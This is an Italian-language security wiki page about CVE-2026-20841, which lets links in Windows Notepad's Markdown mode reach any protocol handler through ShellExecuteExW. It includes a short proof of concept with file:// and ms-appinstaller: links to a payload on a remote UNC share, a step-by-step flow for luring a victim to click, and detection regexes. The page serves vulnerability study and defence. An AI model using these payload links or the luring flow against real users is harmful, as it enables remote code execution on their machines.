# <span class="translation-source-anchor" id="windows-protocol-handler--shellexecute-abuse-markdown-renderers"></span>Abuso di Windows Protocol Handler / ShellExecute (renderer Markdown)

{{#include ../banners/hacktricks-training.md}}

Le applicazioni Windows che visualizzano Markdown o HTML possono passare i link selezionati a `ShellExecuteExW`. Poiché ShellExecute inoltra le richieste agli schemi URI e alle associazioni di file registrati, un renderer deve usare una lista consentita esplicita, anziché presumere che ogni link sia HTTP(S). Il comportamento di Blocco note descritto di seguito riguarda CVE-2026-20841 e non va generalizzato a tutti i renderer.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="shellexecuteexw-surface-in-windows-notepad-markdown-mode"></span>Superficie d’attacco di ShellExecuteExW in modalità Markdown di Blocco note di Windows
- Blocco note seleziona la modalità Markdown **solo per le estensioni `.md`** mediante un confronto di stringhe fisso in `sub_1400ED5D0()`.<sup>[[1]](#references)</sup>
- Link Markdown supportati:
  - Standard: `[text](target)`
  - Autolink: `<target>` (visualizzato come `[target](target)`); entrambe le sintassi sono quindi rilevanti per i payload e il rilevamento.
- I clic sui link vengono elaborati in `sub_140170F60()`, che applica un filtraggio debole e poi chiama `ShellExecuteExW`.
- `ShellExecuteExW` inoltra la richiesta a **qualsiasi gestore di protocollo configurato**, non solo HTTP(S).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="payload-considerations"></span>Considerazioni sui payload
- Le eventuali sequenze `\\` nel link vengono **normalizzate in `\`** prima della chiamata a `ShellExecuteExW`, con ripercussioni sulla creazione di percorsi UNC e sul rilevamento.
- Per impostazione predefinita, i file `.md` **non sono associati a Blocco note**; la vittima deve comunque aprire il file in Blocco note e fare clic sul link, che però è selezionabile una volta visualizzato.
- Schemi di esempio pericolosi:<sup>[[1]](#references)</sup>
  - `file://` per avviare un payload locale o UNC.
  - `ms-appinstaller://` per attivare i flussi di App Installer. Anche altri schemi registrati localmente potrebbero essere sfruttabili.

### <span class="translation-source-anchor" id="minimal-poc-markdown"></span>Markdown PoC minimale
```markdown
[run](file://\\192.0.2.10\\share\\evil.exe)
<ms-appinstaller://\\192.0.2.10\\share\\pkg.appinstaller>
```

### <span class="translation-source-anchor" id="exploitation-flow"></span>Procedura di sfruttamento
1. Crea un **file `.md`** in modo che Blocco note lo visualizzi come Markdown.
2. Inserisci un link che usa uno schema URI pericoloso (`file:`, `ms-appinstaller:` o qualsiasi gestore installato).
3. Distribuisci il file (HTTP/HTTPS/FTP/IMAP/NFS/POP3/SMTP/SMB o simili) e convinci l’utente ad aprirlo in Blocco note.
4. Al clic, il **link normalizzato** viene passato a `ShellExecuteExW` e il gestore di protocollo corrispondente esegue il contenuto indicato nel contesto dell’utente.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="detection-ideas"></span>Idee per il rilevamento
- Monitora i trasferimenti di file `.md` tramite porte/protocolli comunemente usati per distribuire documenti: `20/21 (FTP)`, `80 (HTTP)`, `443 (HTTPS)`, `110 (POP3)`, `143 (IMAP)`, `25/587 (SMTP)`, `139/445 (SMB/CIFS)`, `2049 (NFS)`, `111 (portmap)`.
- Analizza i link Markdown (standard e autolink) e cerca **senza distinzione tra maiuscole e minuscole** `file:` o `ms-appinstaller:`.
- Espressioni regolari indicate dal fornitore per rilevare l’accesso a risorse remote:
```
(\x3C|\[[^\x5d]+\]\()file:(\x2f|\x5c\x5c){4}
(\x3C|\[[^\x5d]+\]\()ms-appinstaller:(\x2f|\x5c\x5c){2}
```
- La correzione del fornitore descritta da ZDI limita le destinazioni accettate ai file locali e a HTTP(S). Estendi i rilevamenti ad altri gestori di protocollo installati, secondo necessità, poiché la superficie di attacco registrata varia da sistema a sistema.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti
- [1] [CVE-2026-20841: esecuzione di codice arbitrario in Blocco note di Windows](https://www.thezdi.com/blog/2026/2/19/cve-2026-20841-arbitrary-code-execution-in-the-windows-notepad)
- [2] [PoC per CVE-2026-20841](https://github.com/BTtea/CVE-2026-20841-PoC)
- [3] [Microsoft Learn — `ShellExecuteExW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-shellexecuteexw)

{{#include ../banners/hacktricks-training.md}}
